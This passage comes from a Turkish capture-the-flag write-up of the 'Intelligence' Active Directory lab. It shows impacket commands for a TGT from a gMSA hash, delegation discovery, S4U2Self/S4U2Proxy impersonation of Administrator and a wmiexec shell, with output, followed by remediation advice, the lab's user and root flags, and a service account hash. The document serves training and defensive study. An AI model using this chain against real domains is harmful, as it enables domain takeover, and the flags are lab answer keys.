**Neden bu sefer çalıştı:** VirtualBox Guest Additions, sanal makinenin saatini periyodik olarak host'un (kendi) saatine geri senkronize edebiliyor — bu servis çalışırken yapılan manuel saat değişiklikleri birkaç saniye içinde geri alınıyordu. Servisi durdurup **gerçek senkronizasyon modunda** (`-q` olmadan) `ntpdate` çalıştırmak, saati DC ile ~7 saat kalıcı olarak hizaladı.

```bash
impacket-getTGT intelligence.htb/SVC_INT$ -hashes :be1e46cf2b5aab1403149cc21e3c9260
```
```text
[*] Saving ticket in SVC_INT$.ccache
```

```bash
export KRB5CCNAME=SVC_INT$.ccache
```

---

### 4.12 Bulgu #9 — Constrained Delegation w/ Protocol Transition Tespiti

```bash
impacket-findDelegation intelligence.htb/SVC_INT$ -hashes :be1e46cf2b5aab1403149cc21e3c9260 -dc-ip 10.129.146.164
```

```text
AccountName  AccountType                          DelegationType                      DelegationRightsTo       SPN Exists
-----------  -----------------------------------  ----------------------------------  -----------------------  ----------
DC$          Computer                             Unconstrained                       N/A                      Yes
svc_int$     ms-DS-Group-Managed-Service-Account  Constrained w/ Protocol Transition  WWW/dc.intelligence.htb  No
```

**Etki — iki ayrı bulgu bir arada:**
- `DC$`'in **Unconstrained Delegation**'a sahip olması tek başına ayrı bir saldırı yüzeyi (coerced authentication + TGT capture), ancak bu angajmanda daha doğrudan bir yol olan `svc_int$` zinciri tercih edildi.
- `svc_int$`'in **Constrained Delegation w/ Protocol Transition**, `WWW/dc.intelligence.htb` servisine sahip olması, bu hesabın **herhangi bir kullanıcıyı impersonate ederek** bu spesifik servise erişebileceği anlamına geliyor — "Protocol Transition" ifadesi, ilk kimlik doğrulamanın Kerberos olmak zorunda olmadığını (S4U2Self ile taklit başlatılabileceğini) belirtiyor.

---

### 4.13 Bulgu #10 — S4U2Self + S4U2Proxy ile Administrator İmpersonasyonu

```bash
impacket-getST intelligence.htb/SVC_INT$ -hashes :be1e46cf2b5aab1403149cc21e3c9260 -spn WWW/dc.intelligence.htb -impersonate Administrator -dc-ip 10.129.146.164
```
```text
[*] Impersonating Administrator
[*] Requesting S4U2self
[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

Saat farkı yine devreye girdi (senkronizasyon tek seferlik ve zamanla tekrar kayıyor) — `ntpdate` tekrar çalıştırılıp komut aynı anda zincirlendi:

```bash
sudo ntpdate 10.129.146.164 && impacket-getST intelligence.htb/SVC_INT$ -hashes :be1e46cf2b5aab1403149cc21e3c9260 -spn WWW/dc.intelligence.htb -impersonate Administrator -dc-ip 10.129.146.164
```

```text
2026-12-10 13:44:03.359180 (-0500) +3600.465245 +/- 0.062951 10.129.146.164 s1 no-leap
CLOCK: time stepped by 3600.465245
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache
```

**Neden bu çalışıyor (S4U2Self + S4U2Proxy mekaniği):**
1. **S4U2Self:** `svc_int$`, kendi kimlik bilgileriyle KDC'ye "Administrator adına kendime bir bilet ver" diyor — "Protocol Transition" sayesinde Administrator'ın gerçek parolasını/hash'ini bilmeye hiç gerek yok.
2. **S4U2Proxy:** Elde edilen bu "Administrator'ı temsil eden" bileti, `svc_int$`'in delege edilmiş olduğu **spesifik servise** (`WWW/dc.intelligence.htb`) karşı kullanılabilir hale getiriyor — sonuç, Administrator kimliğiyle o servise erişim sağlayan bir **hizmet bileti (service ticket)**.

**Elde edilen bilet:** `Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache`

```bash
export KRB5CCNAME=Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache
```

---

### 4.14 Root Flag

```bash
impacket-wmiexec -k -no-pass DC.intelligence.htb
```

```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>dir
 Volume in drive C has no label.
 Volume Serial Number is E3EF-EBBD

 Directory of C:\

04/18/2021  04:52 PM    <DIR>          inetpub
04/18/2021  04:50 PM    <DIR>          IT
06/29/2021  01:30 PM             5,510 License.txt
04/18/2021  04:38 PM    <DIR>          PerfLogs
04/18/2021  04:23 PM    <DIR>          Program Files
04/18/2021  04:21 PM    <DIR>          Program Files (x86)
04/18/2021  05:20 PM    <DIR>          Users
12/10/2026  10:46 AM    <DIR>          Windows
               1 File(s)          5,510 bytes
               7 Dir(s)   5,966,733,312 bytes free

C:\>cd Users/Administrator
C:\Users\Administrator>cd Desktop
C:\Users\Administrator\Desktop>dir
 Volume in drive C has no label.
 Volume Serial Number is E3EF-EBBD

 Directory of C:\Users\Administrator\Desktop

04/18/2021  04:51 PM    <DIR>          .
04/18/2021  04:51 PM    <DIR>          ..
12/10/2026  08:44 AM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   5,966,733,312 bytes free

C:\Users\Administrator\Desktop>type root.txt
7500ef561c75f67cca13b1f9f80ba622
```

**Neden `-spn WWW/...` ile alınan bir bilet `wmiexec` için de yeterli oldu:** Windows, aynı host üzerindeki birçok servisi (WMI/DCOM, SMB, HTTP vb.) genellikle **aynı bilgisayar hesabının kimliğine** bağlı olarak değerlendirir; `WWW` servisi için alınan bir bilet, pratikte aynı makinedeki diğer servislere de (host tabanlı SPN eşdeğerliği nedeniyle) erişim sağlayabiliyor — bu, constrained delegation zincirlerinde sıkça karşılaşılan ve istismar edilen bir davranış.

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | Tahmin edilebilir PDF dosya adlandırması | Halka açık belgelerin brute-force ile keşfedilmesi |
| 2 | PDF metadata/içerik sızıntısı | 30 kullanıcı adı + varsayılan parolanın ele geçirilmesi |
| 3 | Varsayılan parolanın hâlâ kullanılması | `Tiffany.Molina` hesabı (User Flag) |
| 4 | `-UseDefaultCredentials` kullanan zamanlanmış betik | DNS manipülasyonuyla zorlanmış kimlik doğrulama → `Ted.Graves` hash'i |
| 5 | `ITSUPPORT` → `ReadGMSAPassword` → `svc_int$` | gMSA hesabının NT hash'inin okunması |
| 6 | `svc_int$` → Constrained Delegation w/ Protocol Transition | Administrator'ın impersonate edilmesi (Root Flag) |

**Genel Sonuç:** Hiçbir adımda klasik bir "exploit" kullanılmadı — zincirin tamamı **bilgi sızıntısı, zayıf parola hijyeni, güvensiz otomasyon ve AD delegasyon yanlış yapılandırmasının** birleşiminden oluşuyor.

---

## 6. Remediation / Mitigation Önerileri

1. **Tahmin Edilebilir Dosya Adlandırmasının Önlenmesi:** Halka açık dosyalar (PDF, belge vb.) tarih/sıra numarası gibi tahmin edilebilir kalıplarla adlandırılmamalı; rastgele/GUID tabanlı isimlendirme kullanılmalı.
2. **Belge Metadata Temizliği:** Yayınlanmadan önce belgelerdeki `/Creator`, yazar adı gibi metadata alanları temizlenmeli (ör. `exiftool` ile).
3. **Varsayılan Parola Politikası:** Yeni hesaplar için kullanılan varsayılan parola **hesaba özel, rastgele** üretilmeli ve ilk girişte parola değişikliği **zorunlu** kılınmalı (sadece önerilmemeli).
4. **`-UseDefaultCredentials` Kullanımının Gözden Geçirilmesi:** Otomasyon betikleri, kontrolü saldırganın elinde olabilecek dinamik DNS kayıtlarına karşı **asla** entegre Windows kimlik doğrulaması göndermemeli; hedef listesi sabit/onaylı bir whitelist olmalı.
5. **Dinamik DNS Güncelleme Kısıtlaması:** Sıradan kimliği doğrulanmış kullanıcıların AD-entegre DNS bölgesine keyfi kayıt ekleyebilmesi (`Authenticated Users` varsayılan izni) kısıtlanmalı; güvenli dinamik güncelleme ve DNS kayıt ACL'leri sıkılaştırılmalı.
6. **gMSA Erişim Kontrolü:** `ReadGMSAPassword` hakkı yalnızca gerçekten o hesabı kullanması gereken servis/sunuculara (computer object'lere) verilmeli; `ITSUPPORT` gibi geniş kullanıcı gruplarına **asla** tanınmamalı.
7. **Delegasyon Denetimi:** `Unconstrained Delegation` (DC$ için bile olsa farkında olunmalı) ve `Constrained Delegation w/ Protocol Transition` yapılandırmaları düzenli BloodHound taramasıyla gözden geçirilmeli; gereksiz delegasyon hakları kaldırılmalı.
8. **Saat Senkronizasyonu:** Tüm Domain Controller'ların ve istemcilerin doğru NTP kaynaklarıyla senkron kalması, hem operasyonel hem Kerberos güvenliği açısından izlenmeli.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `feroxbuster`, `PyPDF2` (özel Python script), `kerbrute`, `nxc (NetExec)`, `smbmap`, `smbclient`, `responder`, `krbrelayx (dnstool.py)`, `hashcat`, `bloodhound-python` + BloodHound GUI, `gMSADumper` (başarısız), `bloodyAD`, `impacket-getTGT`, `impacket-findDelegation`, `impacket-getST`, `impacket-wmiexec`, `ntpdate`/`rdate`/`timedatectl`

### B. Flags

**User Flag:** `b1f6dfba9e6986178b906da02975aea9`
**Root Flag:** `7500ef561c75f67cca13b1f9f80ba622`
